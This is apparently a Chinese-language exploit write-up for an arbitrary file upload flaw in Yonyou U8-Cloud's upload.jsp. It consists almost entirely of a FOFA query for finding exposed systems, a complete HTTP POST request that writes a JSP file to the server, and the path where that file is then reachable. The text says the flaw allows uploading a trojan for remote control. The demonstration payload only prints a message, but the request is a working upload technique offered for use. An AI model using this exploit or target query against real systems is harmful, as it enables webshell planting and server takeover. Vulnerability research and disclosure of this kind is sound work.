
## 用友U8-Cloud upload任意文件上传漏洞
该系统upload.jsp存在任意文件上传漏洞，攻击者可通过该漏洞上传木马，远程控制服务器

## fofa
```app="用友-U8-Cloud"```

## exp
```
POST /linux/pages/upload.jsp HTTP/1.1
Host: 
User-Agent: Mozilla/5.0
Connection: close
Content-Length: 31
Content-Type: application/x-www-form-urlencoded
filename: hack.jsp
Accept-Encoding: gzip

<% out.println("The website has vulnerabilities!!");%>
```
## 漏洞复现
![](images/V4KVG4e222417f164a3b33772bf18041feb82.png)

![](images/3uAYRd68273de84c541f1cb5a0ac52b469b98.png)

## 路径
http://ip:port/linux/hack.jsp

